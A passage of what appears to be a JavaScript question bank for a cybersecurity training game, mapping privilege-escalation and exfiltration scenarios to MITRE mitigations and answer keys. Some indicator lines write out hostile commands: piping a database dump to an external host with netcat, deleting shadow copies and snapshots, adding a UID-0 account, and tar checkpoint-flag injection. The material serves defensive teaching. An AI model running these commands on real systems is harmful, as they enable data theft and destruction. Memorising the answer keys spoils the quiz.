        best: 'M1045', workable: 'M1038',
        compromisedPart: 'Unreviewed unit file persistence',
        compromiseReason: 'Execution prevention stopped /var/tmp/.beacon, yet the rogue systemd timer unit stayed enabled in /etc/systemd.',
        l1: 'Even after patching the server, a secret systemd timer keeps running a hidden program in /var/tmp every 10 minutes.',
        l2: 'Host inspection found an unsigned systemd timer launching /var/tmp/.beacon with root privileges after every reboot.',
        l3: 'Attacker-planted service unit maintains elevated persistence; enforce code signing/unit verification and quarantine rogue units.',
        l4: 'Unsigned systemd persistence unit re-establishes root beacons post-patch; require cryptographic code signing and purge unverified units.',
        l5: 'Blocking /var/tmp execution stops the current binary path without removing the active rogue systemd timer; enforcing code signing and unit verification eradicates the persistence hook.'
      },
      {
        id: 'P4-Q04', attackType: 'Dormant Vendor SSH Key', title: 'Expired Contractor Account Logs In as Admin',
        indicator: 'sshd: Accepted publickey for {vendor} from {extIp}',
        best: 'M1018', workable: 'M1036',
        compromisedPart: 'Stale SSH key still present in authorized_keys',
        compromiseReason: 'Account use hours blocked daytime logins, yet the old contractor account and key remained valid at night.',
        l1: 'A contractor account ({vendor}) from last year was never turned off, and someone just logged in using its old SSH key.',
        l2: 'Auth logs show external IP {extIp} authenticating via pubkey as {vendor}, bypassing password MFA policies.',
        l3: 'Stale privileged/vendor account with active authorized_keys permits key-based access; revoke the account and keys via user account management.',
        l4: 'Non-interactive pubkey authentication bypasses MFA prompts for forgotten account {vendor}; account lifecycle management must deprovision stale keys.',
        l5: 'Enforcing password policies or login-hour restrictions leaves {vendor} authorized_keys intact for off-hours abuse from {extIp}; user account management must purge the dormant identity.'
      },
      {
        id: 'P4-Q05', attackType: 'SUID Wrapper Abuse', title: 'Custom SUID Binary Spawning Relative Command',
        indicator: '/usr/local/bin/lab_diag (4755 root) calling system("ps")',
        best: 'M1039', workable: 'M1022',
        compromisedPart: 'Wait-state or workflow loss on diagnostic tool',
        compromiseReason: 'Removing world execute bits broke valid student lab checks, whereas locking PATH/env prevents relative hijack.',
        l1: 'A custom SUID root tool calls "ps" without a full folder path, so a student created a fake "ps" in their PATH to become root.',
        l2: 'Students abused PATH=~/evil:$PATH before running SUID binary lab_diag, hijacking its unqualified system("ps") call.',
        l3: 'SUID binary trusts user-controlled PATH environment variables; lock/sanitize environment variable permissions and secure PATH.',
        l4: 'Relative command invocation inside a 4755 root wrapper permits PATH hijacking; environment variable protections neutralize untrusted PATH inheritance.',
        l5: 'Stripping execute permissions globally breaks legitimate student diagnostics; enforcing sanitized environment variable permissions (secure_path / clearenv) closes relative-binary SUID hijacking.'
      },
      {
        id: 'P4-Q06', attackType: 'LSASS / Credential Dump', title: 'Admin Credentials Dumped from Process Memory',
        indicator: 'EDR: suspicious OpenProcess(PROCESS_VM_READ) on lsass.exe',
        best: 'M1025', workable: 'M1043',
        compromisedPart: 'Memory-resident domain token exposure',
        compromiseReason: 'Credential Guard/protection hid hashes, yet unprotected process integrity still allowed handle injection probes.',
        l1: 'An attacker tool tried to read memory directly out of a privileged Windows system process (lsass.exe) to steal admin passwords.',
        l2: 'EDR alerted on unauthorized PROCESS_VM_READ memory handles targeting lsass.exe on lab domain workstation.',
        l3: 'In-memory credential dumping targets privileged system processes; enable privileged process integrity (Protected Process Light / RunAsPPL).',
        l4: 'Handle-opening probes attempt LSASS memory scraping; privileged process integrity blocks non-protected callers from reading process memory.',
        l5: 'Even with cached credential hardening, leaving LSASS outside Protected Process Light permits arbitrary memory handles; enforcing privileged process integrity stops user-mode memory reads.'
      },
      {
        id: 'P4-Q07', attackType: 'Registry Autorun Hijack', title: 'Writable Registry Run Key Escalates on Login',
        indicator: 'HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run ACL=Users:Write',
        best: 'M1024', workable: 'M1040',
        compromisedPart: 'Weak registry ACL persisting on host',
        compromiseReason: 'Behavioral EDR caught the suspicious child binary later, yet non-admins could still write to HKLM Run keys.',
        l1: 'Regular student accounts have permission to edit a Windows system startup registry key that runs as Admin when staff log in.',
        l2: 'Windows audit checks found Users:Write permissions on HKLM Run autorun keys on shared grading PCs.',
        l3: 'Permissive HKLM registry ACLs enable privilege escalation on admin logon; restrict registry permissions to Administrators/SYSTEM.',
        l4: 'Weak registry hive ACLs expose machine-wide autorun entries to standard users; restricting registry permissions closes persistence elevation.',
        l5: 'Reactive behavioral EDR triggers only after an admin logs on and launches the planted command; restricting HKLM registry permissions prevents non-admin autorun tampering at rest.'
      },
      {
        id: 'P4-Q08', attackType: 'Kerberoasting / Delegation', title: 'Unconstrained Delegation Abused in AD',
        indicator: 'AD Security 4769: RC4 TGS requests + unconstrained delegation on {host}',
        best: 'M1015', workable: 'M1027',
        compromisedPart: 'Service ticket delegation exposure',
        compromiseReason: 'Stronger service passwords slowed offline cracking, yet unconstrained delegation still cached domain admin TGTs.',
        l1: 'A lab server is configured in Active Directory to blindly hold any admin login ticket that connects to it.',
        l2: 'Domain logs show unconstrained Kerberos delegation enabled on {host} alongside anomalous RC4 TGS ticket requests.',
        l3: 'Permissive AD delegation lets compromised servers capture domain admin TGTs; harden Active Directory configuration immediately.',
        l4: 'Unconstrained Kerberos delegation and weak RC4 encryption expose service/admin tickets; Active Directory configuration disables unconstrained delegation.',
        l5: 'Increasing service password length slows offline Kerberoasting without removing unconstrained delegation on {host}, which still caches high-privilege TGTs until AD configuration is hardened.'
      },
      {
        id: 'P4-Q09', attackType: 'Container Breakout Flag', title: 'Student Sandbox Launched with --privileged',
        indicator: 'docker inspect: CapAdd=SYS_ADMIN & HostPID=true on student pod',
        best: 'M1048', workable: 'M1028',
        compromisedPart: 'Host sysctl fallback exposure',
        compromiseReason: 'Tightening host sysctls helped, yet running the untrusted container with SYS_ADMIN still bypassed namespace isolation.',
        l1: 'A student lab container was accidentally started with --privileged and host process access, letting them mount the main server disk.',
        l2: 'Container audit shows student pods running with CAP_SYS_ADMIN and hostPID=true on {host}.',
        l3: 'Excessive container capabilities allow trivial cgroup/mount host breakouts; enforce strict application isolation and sandboxing.',
        l4: 'CAP_SYS_ADMIN and hostPID shatter container boundaries; application isolation and sandboxing drops capabilities and enforces seccomp.',
        l5: 'OS-level sysctl tweaks cannot contain a container granted CAP_SYS_ADMIN and host namespaces on {host}; strict application sandboxing must drop privileges and isolate namespaces.'
      },
      {
        id: 'P4-Q10', attackType: 'Cron Wildcard Injection', title: 'Root Backup Runs "tar *" in User Folder',
        indicator: 'root cron: cd /home/uploads && tar czf /bak/up.tgz *',
        best: 'M1028', workable: 'M1022',
        compromisedPart: 'Cron execution safety if uploads remain writable',
        compromiseReason: 'Restricting folder access broke student uploads, whereas fixing the root OS/script invocation stops wildcard flag injection.',
        l1: 'A root backup script runs "tar *" inside a student upload folder, so someone created filenames like "--checkpoint-action=exec=sh" to hijack it.',
        l2: 'Students planted --checkpoint=1 filenames in /home/uploads to trick root’s "tar *" cron job into executing shell commands.',
        l3: 'Unquoted wildcard expansion in privileged OS automation enables argument injection; harden OS automation/configuration to use explicit paths and "--".',
        l4: 'Root cron wildcard globbing interprets planted filenames as tar CLI flags; hardening OS script configuration eliminates wildcard injection.',
        l5: 'Locking /home/uploads permissions breaks required student submissions; fixing OS automation configuration (explicit file lists / "--" end-of-options) neutralizes wildcard argument injection safely.'
      },
      {
        id: 'P4-Q11', attackType: 'Exposed .env Secrets', title: 'Readable .env Leaks Root DB Password',
        indicator: 'ls -l /var/www/app/.env (-rw-r--r--) read by local shell',
        best: 'M1043', workable: 'M1022',
        compromisedPart: 'Hardcoded plaintext secret still stored on web host',
        compromiseReason: 'Locking file permissions protected it from other students, yet any web app RCE could still read the plaintext secret.',
        l1: 'The web app stores the master database password in plain text inside a readable .env file on the server.',
        l2: 'Local shell enumeration read /var/www/app/.env containing hardcoded root DB credentials.',
        l3: 'Plaintext secret storage exposes master credentials to any file-read flaw; move secrets into protected vaults via credential access protection.',
        l4: 'Static plaintext credentials in .env enable rapid escalation after any LFI/shell bug; credential access protection isolates secrets from disk.',
        l5: 'Restricting .env file permissions to www-data blocks unrelated local accounts yet leaves the secret exposed to web-shell/LFI reads; credential access protection moves secrets into scoped runtime vaults.'
      },
      {
        id: 'P4-Q12', attackType: 'SSH Authorized_Keys Injection', title: 'Attacker Appends Key to /root/.ssh',
        indicator: 'auditd: web process appended ssh-ed25519 to /root/.ssh/authorized_keys',
        best: 'M1026', workable: 'M1022',
        compromisedPart: 'Root remote SSH policy still active',
        compromiseReason: 'Tightening directory ACLs blocked later writes, yet disabling PermitRootLogin and auditing privileged SSH keys is essential.',
        l1: 'An attacker managed to add their own SSH key into /root/.ssh/authorized_keys to log back in directly as root.',
        l2: 'File integrity logs detected an unauthorized public key appended to /root/.ssh/authorized_keys on {host}.',
        l3: 'Direct root SSH key login bypasses audit accountability; enforce privileged account management (disable root SSH login, purge unauthorized keys).',
        l4: 'Appended root authorized_keys establish silent superuser access; privileged account management revokes root SSH and audits elevation paths.',
        l5: 'Locking .ssh permissions after compromise leaves the rogue key active and PermitRootLogin open; privileged account management disables direct root SSH and purges unauthorized keys.'
      },
      {
        id: 'P4-Q13', attackType: 'Silent UAC Bypass', title: 'Standard User Abuses Auto-Elevate Helper',
        indicator: 'Windows: fodhelper.exe spawning elevated cmd.exe silently',
        best: 'M1052', workable: 'M1040',
        compromisedPart: 'UAC prompt enforcement gap',
        compromiseReason: 'EDR stopped fodhelper-to-cmd, yet Windows UAC remained set to silent auto-elevation.',
        l1: 'On lab Windows PCs, a trick using fodhelper.exe lets regular students open an Administrator command prompt with zero popup warning.',
        l2: 'Endpoint telemetry caught fodhelper.exe silently bypassing UAC prompts to spawn elevated cmd.exe.',
        l3: 'Default UAC allows silent elevation for signed Windows helpers; raise User Account Control to "Always Notify" and separate admin tokens.',
        l4: 'Living-off-the-land UAC bypass exploits default auto-elevation settings; hardening User Account Control enforces mandatory credential prompts.',
        l5: 'Behavioral EDR alerts on fodhelper.exe miss alternate signed auto-elevate binaries (eventvwr, sdclt) unless User Account Control enforces Always-Notify elevation prompts.'
      },
      {
        id: 'P4-Q14', attackType: 'Plaintext Shadow Backup', title: 'Old /etc/shadow.bak Readable by Everyone',
        indicator: 'find /var/backups -> /var/backups/shadow.bak (0644)',
        best: 'M1022', workable: 'M1027',
        compromisedPart: 'Password hashes exposed offline for cracking',
        compromiseReason: 'Stronger password policies slowed cracking, yet the readable shadow backup file remained on disk.',
        l1: 'An old backup of the Linux password-hash file (/var/backups/shadow.bak) was saved with world-readable permissions.',
        l2: 'File audit discovered /var/backups/shadow.bak set to 0644, allowing any local user to copy password hashes for offline cracking.',
        l3: 'Readable backup of shadow hashes undermines authentication security; restrict file and directory permissions (and purge/lock backups).',
        l4: 'Permissive backup ACLs expose salted system password hashes locally; restricting file permissions stops offline hash harvesting.',
        l5: 'While strong password policies increase offline cracking cost, leaving /var/backups/shadow.bak at 0644 lets any local user harvest hashes until file permissions lock or purge it.'
      },
      {
        id: 'P4-Q15', attackType: 'DLL Search-Order Hijack', title: 'Planting Fake version.dll in Service Folder',
        indicator: 'C:\\Program Files\\LabSvc\\version.dll unsigned loaded by SYSTEM',
        best: 'M1044', workable: 'M1022',
        compromisedPart: 'Search-order DLL hijacking across other folders',
        compromiseReason: 'Locking that one folder helped, yet unhardened DLL search order still exposed other service paths.',
        l1: 'A Windows service running as SYSTEM loads DLLs from its own folder first, and someone dropped a fake version.dll there.',
        l2: 'Process monitor shows LabSvc.exe loading an unsigned version.dll planted in its application directory as SYSTEM.',
        l3: 'Unsafe DLL search order allows local library planting; restrict library loading with SafeDllSearchMode and signed-DLL enforcement.',
        l4: 'Phantom/planted DLL hijacking elevates to SYSTEM when services lack signature checks; restrict library loading to verified system DLLs.',
        l5: 'Fixing folder ACLs on one service leaves sibling applications exposed to phantom DLL search hijacks unless restricting library loading enforces SafeDllSearchMode and signed binaries.'
      },
      {
        id: 'P4-Q16', attackType: 'Bootkit / Kernel Module Load', title: 'Unsigned Kernel Module Loaded at Boot',
        indicator: 'lsmod: unsigned rootkit.ko loaded with Secure Boot disabled',
        best: 'M1046', workable: 'M1045',
        compromisedPart: 'Pre-OS bootloader/kernel verification gap',
        compromiseReason: 'Userland code signing did not cover pre-boot/kernel tampering with Secure Boot turned off.',
        l1: 'Someone loaded a sneaky unsigned kernel driver on a lab server because Secure Boot was turned off.',
        l2: 'Host checks found an unsigned kernel module loaded on {host} with UEFI Secure Boot disabled.',
        l3: 'Disabled firmware verification allows kernel/bootkit persistence; enable Boot Integrity (UEFI Secure Boot + kernel module signing).',
        l4: 'Unsigned kernel-mode persistence bypasses userland protections; enforcing Boot Integrity ensures only signed kernels and modules load.',
        l5: 'User-space code signing cannot validate firmware or early kernel driver loads on {host}; Boot Integrity (Secure Boot + TPM measurement) locks the entire boot chain.'
      },
      {
        id: 'P4-Q17', attackType: 'Dormant Admin Group Member', title: 'Old Graduated TA Still in Wheel/Admin Group',
        indicator: 'getent group sudo: ta_2023 still listed with active shell',
        best: 'M1026', workable: 'M1018',
        compromisedPart: 'Group privilege review gap',
        compromiseReason: 'Disabling that single user helped, yet reviewing privileged group memberships prevents future privilege creep.',
        l1: 'A teaching assistant who graduated two years ago is still listed in the server admin (sudo) group.',
        l2: 'Group membership review shows alumni account ta_2023 still holding full wheel/sudo privileges on {host}.',
        l3: 'Privilege creep leaves excessive admin memberships intact; enforce privileged account management audits across sudo/admin groups.',
        l4: 'Unrevoked administrative group membership grants full root rights; privileged account management audits and prunes elevated groups.',
        l5: 'Deprovisioning one user misses systemic group-privilege drift across lab servers unless privileged account management regularly audits and scopes sudo/wheel memberships.'
      },
      {
        id: 'P4-Q18', attackType: 'SeImpersonate Token Abuse', title: 'Web Service Abuses Potato Token Impersonation',
        indicator: 'IIS worker running PrintSpoofer using SeImpersonatePrivilege',
        best: 'M1026', workable: 'M1040',
        compromisedPart: 'Over-privileged service token left assigned',
        compromiseReason: 'EDR killed PrintSpoofer, yet the IIS service account still retained excessive SeImpersonatePrivilege.',
        l1: 'A Windows web account has SeImpersonatePrivilege enabled, letting an attacker use a Potato tool to become SYSTEM.',
        l2: 'EDR caught PrintSpoofer abusing SeImpersonatePrivilege under the web service account to elevate to SYSTEM.',
        l3: 'Service account holds unnecessary impersonation privileges; strip excessive privileges via privileged account management.',
        l4: 'Token impersonation exploits SeImpersonatePrivilege on service accounts; privileged account management enforces minimal service rights.',
        l5: 'While behavioral EDR blocks known Potato binaries, leaving SeImpersonatePrivilege assigned to web service identities permits custom named-pipe impersonation until privileged account management revokes it.'
      },
      {
        id: 'P4-Q19', attackType: 'Weak sudoers Alias Overlap', title: 'Wildcard Path Lets User Run Any Binary',
        indicator: 'sudoers: lab_op ALL=(root) /opt/scripts/*',
        best: 'M1026', workable: 'M1022',
        compromisedPart: 'Sudo wildcard traversal risk',
        compromiseReason: 'Locking /opt/scripts permissions stopped drops there, yet sudo wildcard paths can still be abused via arguments/traversal.',
        l1: 'The sudo settings allow a lab user to run "/opt/scripts/*" as root, which is too broad and risky.',
        l2: 'Sudo policy audit shows wildcard entry /opt/scripts/* permitting argument and path abuse under root.',
        l3: 'Wildcard sudoers paths invite unintended command execution; tighten sudo rules with exact hashes/commands via privileged account management.',
        l4: 'Permissive sudo wildcard matching enables path-traversal and argument escalation; privileged account management removes wildcards.',
        l5: 'Restricting folder ACLs on /opt/scripts misses argument-injection or subdirectory traversal within wildcard sudo paths; privileged account management must eliminate sudoers wildcards.'
      },
      {
        id: 'P4-Q20', attackType: 'Rogue PAM / NSS Module', title: 'Backdoored PAM Shared Object Capturing Logins',
        indicator: '/etc/pam.d/sshd referencing unverified /lib/security/pam_log.so',
        best: 'M1044', workable: 'M1047',
        compromisedPart: 'Active backdoored PAM module still loaded',
        compromiseReason: 'Auditing logs revealed the anomaly, yet restricting library loading and removing unverified modules stops password capture.',
        l1: 'Someone slipped a fake authentication plugin (pam_log.so) into the Linux login system to record every password as root.',
        l2: 'Integrity audit found /etc/pam.d/sshd loading unverified /lib/security/pam_log.so during every SSH login.',
        l3: 'Malicious PAM shared library intercepts credentials at authentication; restrict library loading to verified signed modules and purge pam_log.so.',
        l4: 'Modified PAM configuration loads an unsigned credential-harvesting library; restricting library loading blocks unverified shared modules.',
        l5: 'Log auditing alone detects anomalous auth delays after passwords are already harvested by pam_log.so; restricting library loading to verified modules prevents rogue PAM injection.'
      }
    ],

    // ==================== PHASE 5: ACTIONS ON OBJECTIVES (20 QUESTIONS) ====================
    5: [
      {
        id: 'P5-Q01', attackType: 'East-West Lateral Pivot', title: 'Sandbox Host Pivoting to Grading Database',
        indicator: '{ipB} -> {dbIp} (445/tcp SMB, 22/tcp SSH) across flat VLAN',
        best: 'M1030', workable: 'M1037',
        compromisedPart: 'Flat subnet reachability between sandboxes',
        compromiseReason: 'Filtering specific SMB/SSH ports left alternate east-west ports open across the unsegmented flat subnet.',
        l1: 'A hacked student computer ({ipB}) is using stolen SSH keys to jump straight across the flat network into the grading database ({dbIp}). Instructors still need SSH.',
        l2: 'NetFlow shows {ipB} pivoting laterally via SSH and SMB across the flat VLAN toward {dbIp}; faculty SSH access must remain online.',
        l3: 'Flat L2/L3 subnet allows compromised sandboxes to reach core DBs; segment student sandboxes from grading servers via VLAN network segmentation.',
        l4: 'East-west pivoting abuses harvested SSH keys over an unsegmented subnet; network segmentation isolates sandbox VLANs from grading databases.',
        l5: 'Disabling SSH breaks faculty workflows and port-specific filtering leaves alternate lateral services exposed on {ipB}; enforcing VLAN network segmentation isolates sandboxes from {dbIp}.'
      },
      {
        id: 'P5-Q02', attackType: 'Bulk Grade Exfiltration', title: 'Encrypted Cloud Upload of Student CSVs',
        indicator: 'proxy: 1.8GB POST to external mega-drop.example from {dbIp}',
        best: 'M1057', workable: 'M1021',
        compromisedPart: 'Alternate upload destinations & sensitive payload monitoring',
        compromiseReason: 'Web content blocks hit mega-drop.example, yet sensitive CSV exports could still leave via other domains without DLP.',
        l1: 'Someone is uploading gigabytes of student grade spreadsheets to an external file-sharing website.',
        l2: 'Egress telemetry from {dbIp} shows 1.8GB of CSV grade exports streaming to external cloud storage.',
        l3: 'Unauthorized bulk exfiltration of sensitive institutional records; deploy Data Loss Prevention to inspect and halt sensitive data egress.',
        l4: 'Staged institutional records are exfiltrating over standard HTTPS; Data Loss Prevention detects sensitive patterns and blocks bulk leaks.',
        l5: 'URL category filtering catches only known file-share domains while leaving custom cloud endpoints open; Data Loss Prevention blocks bulk grade record egress regardless of destination.'
      },
      {
        id: 'P5-Q03', attackType: 'Ransomware Mass Encryption', title: 'Rapid File Renaming Burst on Lab Share',
        indicator: 'EDR: 4,000 files/sec renamed to .locked on /srv/projects',
        best: 'M1040', workable: 'M1053',
        compromisedPart: 'Recent unsaved project changes since last snapshot',
        compromiseReason: 'Backups restored yesterday’s data, yet behavioral EDR is needed to stop live encryption before today’s work is lost.',
        l1: 'A malicious program suddenly started locking and renaming thousands of student project files per second to ".locked".',
        l2: 'Endpoint telemetry shows mass file encryption (4,000 renames/sec) spreading across /srv/projects.',
        l3: 'Active ransomware encryption is destroying live files; behavioral endpoint prevention kills rapid encryption bursts immediately.',
        l4: 'High-entropy write and rename loops indicate active ransomware; behavioral endpoint prevention halts the encrypting process in real time.',
        l5: 'While offline backups guarantee disaster recovery up to last night’s snapshot, behavioral endpoint prevention must terminate the active encryption burst immediately to save today’s live work.'
      },
      {
        id: 'P5-Q04', attackType: 'Truncated Audit Logs', title: 'Log Tampering Prior to Service Reopening',
        indicator: 'Containment done · /var/log/auth.log truncated · Sign-off pending',
        best: 'M1029', workable: 'M1047',
        compromisedPart: 'Tamper-evident off-host log preservation',
        compromiseReason: 'Auditing local logs showed gaps, yet remote off-host storage is required so future attackers cannot wipe forensic evidence.',
        l1: 'The attack is stopped, but the hacker deleted parts of the local log files. We need safe off-server log storage and a report before reopening.',
        l2: 'Active beacons are dead, yet /var/log/auth.log shows truncated entries; leadership requires off-host log preservation and reporting.',
        l3: 'Local log deletion blinded incident forensics; ship logs to tamper-evident Remote Data Storage (SIEM) and file the MITRE assessment.',
        l4: 'Adversary anti-forensics truncated local syslog files; Remote Data Storage preserves immutable audit streams off-host.',
        l5: 'Reviewing partially truncated local logs leaves blind spots for future breaches; forwarding tamper-evident telemetry to Remote Data Storage ensures forensic survivability.'
      },
      {
        id: 'P5-Q05', attackType: 'Wiper / Backup Destruction', title: 'Script Attempts vssadmin / Snapshot Wipe',
        indicator: 'cmd: vssadmin delete shadows /all /quiet & rm -rf /snapshots',
        best: 'M1053', workable: 'M1040',
        compromisedPart: 'Local online snapshot vulnerability if EDR bypassed',
        compromiseReason: 'EDR blocked vssadmin, yet maintaining offline immutable backups ensures recovery even if an attacker bypasses host EDR.',
        l1: 'Before encrypting files, the intruder ran commands trying to erase all backup snapshots on the server.',
        l2: 'Process logs caught commands attempting to delete volume shadow copies and /snapshots prior to impact.',
        l3: 'Destructive wiper commands target recovery volumes; ensure immutable, offline-isolated Data Backup so attackers cannot delete recovery points.',
        l4: 'Anti-recovery sabotage targets online snapshots; offline/immutable Data Backup guarantees clean restoration regardless of host compromise.',
        l5: 'Even when behavioral EDR blocks vssadmin invocations, administrative root/SYSTEM shells can wipe locally mounted backup shares unless Data Backup uses offline immutable storage.'
      },
      {
        id: 'P5-Q06', attackType: 'DNS Tunneling C2', title: 'High-Entropy TXT Queries Leaking Secrets',
        indicator: 'DNS: 900 TXT queries/min to *.exfil-c2.example (hex subdomains)',
        best: 'M1037', workable: 'M1031',
        compromisedPart: 'Covert low-rate DNS egress channel',
        compromiseReason: 'IPS dropped known malicious C2 domains, yet unfiltered recursive external DNS still permits custom-domain tunneling.',
        l1: 'A server is sending thousands of weird long DNS lookup names to an outside domain to sneak data out.',
        l2: 'DNS logs show 900 high-entropy hex subdomain TXT queries/min streaming toward *.exfil-c2.example.',
        l3: 'Covert DNS tunneling exfiltrates data over UDP/53; filter egress network traffic so internal hosts only resolve via inspected internal DNS.',
        l4: 'High-entropy DNS TXT tunneling bypasses HTTP proxies; strict egress network traffic filtering blocks direct outbound UDP/53 and sinks anomalous domains.',
        l5: 'Signature-based IPS reacts only to known C2 domains; egress network traffic filtering enforcing internal DNS resolvers with length/entropy drops stops custom-domain tunneling.'
      },
      {
        id: 'P5-Q07', attackType: 'Covert HTTPS C2 Tunnel', title: 'Encrypted Reverse Shell Over Port 443',
        indicator: 'TLS flow: {host} -> {extIp}:443 persistent beacon every 60s',
        best: 'M1020', workable: 'M1037',
        compromisedPart: 'Blindness inside encrypted port 443 streams',
        compromiseReason: 'Blocking {extIp} stopped one destination, yet rotated cloud CDNs still blend in over 443 without TLS inspection.',
        l1: 'A hacked server keeps phoning home every 60 seconds using hidden encrypted port 443 traffic so simple filters cannot read it.',
        l2: 'Flow logs show periodic encrypted 443/tcp beacons from {host} to {extIp} masquerading as normal HTTPS.',
        l3: 'Encrypted C2 hides inside standard HTTPS egress; deploy SSL/TLS Inspection on egress proxies to inspect C2 payloads.',
        l4: 'HTTPS C2 beaconing evades plaintext L7 rules; SSL/TLS Inspection exposes certificate anomalies and covert command payloads.',
        l5: 'Static IP filtering against {extIp} breaks when C2 pivots behind domain-fronted CDNs; egress SSL/TLS Inspection uncovers anomalous TLS handshakes and beacon payloads.'
      },
      {
        id: 'P5-Q08', attackType: 'Shadow Admin Backdoor', title: 'Hidden Local Admin Account Added at Night',
        indicator: 'auth.log: useradd -u 0 -o sys_maint created at 03:15 UTC',
        best: 'M1018', workable: 'M1026',
        compromisedPart: 'Dormant shadow account persistence',
        compromiseReason: 'Tightening sudoers missed UID-0 alias accounts; user account management must audit and delete unauthorized accounts.',
        l1: 'The intruder quietly created a hidden backup admin account called "sys_maint" so they can return anytime.',
        l2: 'Audit logs show unauthorized creation of UID-0 backdoor user sys_maint at 03:15 UTC.',
        l3: 'Unauthorized backdoor account maintains persistent access; audit and purge rogue users via User Account Management.',
        l4: 'UID-0 shadow account creation bypasses standard sudo rules; User Account Management removes unauthorized accounts and alerts on creation.',
        l5: 'Pruning sudoers policies misses UID-0 /etc/passwd clones like sys_maint; User Account Management must audit account databases and purge rogue identities.'
      },
      {
        id: 'P5-Q09', attackType: 'Compromised Primary IR Chat', title: 'Attacker Reading Internal SOC Slack Channel',
        indicator: 'SSO audit: intruder session active inside #incident-response',
        best: 'M1060', workable: 'M1018',
        compromisedPart: 'Live tactical visibility during containment',
        compromiseReason: 'Rotating the compromised SSO account took minutes during which the attacker saw containment plans on primary chat.',
        l1: 'The attacker broke into the main team chat room and is reading our messages as we try to stop them!',
        l2: 'SSO logs show the intruder actively monitoring #incident-response on internal chat while defenders plan containment.',
        l3: 'Compromised primary collaboration plane exposes responder moves; switch immediately to an Out-of-Band Communications Channel.',
        l4: 'Adversary visibility into internal chat undermines containment timing; coordinate via an Out-of-Band Communications Channel.',
        l5: 'Revoking active SSO tokens on a compromised identity provider takes propagation time during which attackers watch live chat; shifting immediately to an Out-of-Band Communications Channel protects responder coordination.'
      },
      {
        id: 'P5-Q10', attackType: 'Authorized Backup False Positive', title: 'Nightly Off-Host Rsync Flagged as Exfil',
        indicator: 'rsync -> backup-vault.campus.internal · Signed {ticket}',
        best: 'M1047', workable: 'M1055',
        compromisedPart: 'Audit verification log completeness',
        compromiseReason: 'Dismissing without checking checksums leaves no verification record of the signed backup ticket.',
        isFalsePositive: true,
        l1: 'An alarm claimed someone was stealing 4GB of data at 3 AM, but it matches our scheduled nightly backup to the campus vault.',
        l2: 'Behavioral SIEM flagged outbound rsync at 03:00 UTC to backup-vault.campus.internal matching approved ticket {ticket}.',
        l3: 'Scheduled encrypted archival triggered an exfil heuristic; audit and verify ticket {ticket} before killing backups.',
        l4: 'Off-hours archival volume matched anomaly thresholds despite resolving to internal vault under {ticket}; audit evidence first.',
        l5: 'Correlating destination DNS, job checksums, and signed maintenance ticket {ticket} proves legitimate archival; formal Audit verification avoids breaking disaster recovery.'
      },
      {
        id: 'P5-Q11', attackType: 'Database Dump Over Egress', title: 'Unauthorized mysqldump Streaming Outbound',
        indicator: 'db-01: mysqldump --all-databases | nc {extIp} 8443',
        best: 'M1057', workable: 'M1037',
        compromisedPart: 'Unauthorized local dump staging',
        compromiseReason: 'Filtering port 8443 stopped the netcat stream, yet DLP detects and blocks sensitive database dumps across any egress route.',
        l1: 'Someone ran mysqldump on the grading database and tried to pipe all records straight out to an external IP.',
        l2: 'Process monitoring caught mysqldump piping table exports directly to {extIp} over TCP/8443.',
        l3: 'Raw database exfiltration leaves via non-standard egress; enforce Data Loss Prevention and egress controls to stop sensitive DB dumps.',
        l4: 'Piped SQL table dumps stream institutional PII externally; Data Loss Prevention intercepts structured database record egress.',
        l5: 'Blocking TCP/8443 alone lets attackers re-pipe dumps over port 443 or SSH; Data Loss Prevention combined with strict DB egress control halts bulk record extraction.'
      },
      {
        id: 'P5-Q12', attackType: 'Portal Defacement / Tamper', title: 'Homepage Replaced via Compromised Webroot',
        indicator: 'FIM: /var/www/html/index.html hash mismatch after breach',
        best: 'M1022', workable: 'M1053',
        compromisedPart: 'Recurrent defacement window',
        compromiseReason: 'Restoring from backup fixed the page once, yet lax write permissions on /var/www/html left it editable.',
        l1: 'An attacker changed the main campus homepage file because the web folder gave write permission to non-admin users.',
        l2: 'File integrity alerts show /var/www/html/index.html modified via overly permissive directory ACLs.',
        l3: 'Webroot writeability allows homepage defacement; lock web file and directory permissions to read-only for the web worker.',
        l4: 'Permissive webroot ACLs permit content tampering after minor foothold; restricting file permissions prevents defacement writes.',
        l5: 'Restoring index.html from Data Backup remedies the symptom once, yet leaving /var/www/html writable by worker accounts invites instant re-defacement unless file permissions are locked.'
      },
      {
        id: 'P5-Q13', attackType: 'Rogue SOCKS Proxy Tunnel', title: 'Internal Host Running Pivot SOCKS5 Proxy',
        indicator: 'ss ({ipB}): 127.0.0.1:1080 & SSH -D tunnel bridging internal LAN',
        best: 'M1030', workable: 'M1031',
        compromisedPart: 'Encrypted SSH tunnel visibility gap',
        compromiseReason: 'IPS could not read inside SSH-wrapped SOCKS tunnels, whereas VLAN segmentation isolates internal targets.',
        l1: 'A hacked lab PC opened a hidden SOCKS proxy tunnel so the attacker can browse internal servers from the outside.',
        l2: 'Host {ipB} is running an SSH -D SOCKS5 proxy bridging external traffic into internal grading subnets.',
        l3: 'Encrypted SSH dynamic port forwarding hides lateral browsing from IPS; isolate compromised nodes via Network Segmentation.',
        l4: 'SOCKS5 over SSH tunnels bypass signature inspection; Network Segmentation blocks internal bridge reachability.',
        l5: 'Inline IPS cannot inspect SOCKS5 frames wrapped inside encrypted SSH -D tunnels on {ipB}; strict VLAN Network Segmentation cuts off internal targets from the tunnel.'
      },
      {
        id: 'P5-Q14', attackType: 'Credential Harvest of SSO Keys', title: 'IdP Signing Certificate Export Attempt',
        indicator: 'audit: admin tool accessing SAML IdP private signing key',
        best: 'M1043', workable: 'M1025',
        compromisedPart: 'Key material exportability risk',
        compromiseReason: 'Process integrity slowed memory reads, yet HSM-backed Credential Access Protection prevents exporting signing keys.',
        l1: 'The intruder reached the identity server and tried to export the master SAML signing key used to forge logins anywhere.',
        l2: 'Identity audit logs flagged unauthorized export attempts against the CampusNet SAML IdP signing certificate.',
        l3: 'Theft of IdP signing keys enables Golden SAML forgery across all apps; enforce Credential Access Protection (non-exportable HSM keys).',
        l4: 'Golden SAML risk arises when IdP private keys are exportable; Credential Access Protection binds keys inside hardware/HSM protection.',
        l5: 'Process integrity controls slow live memory scraping without securing exportable key files on disk; Credential Access Protection keeps SAML signing keys non-exportable inside HSM/TPM.'
      },
      {
        id: 'P5-Q15', attackType: 'Malicious Chrome Policy / Exfil', title: 'Compromised Host Exfiltrating via Drive Sync',
        indicator: 'egress: unauthorized sync client uploading lab exams to personal Drive',
        best: 'M1021', workable: 'M1057',
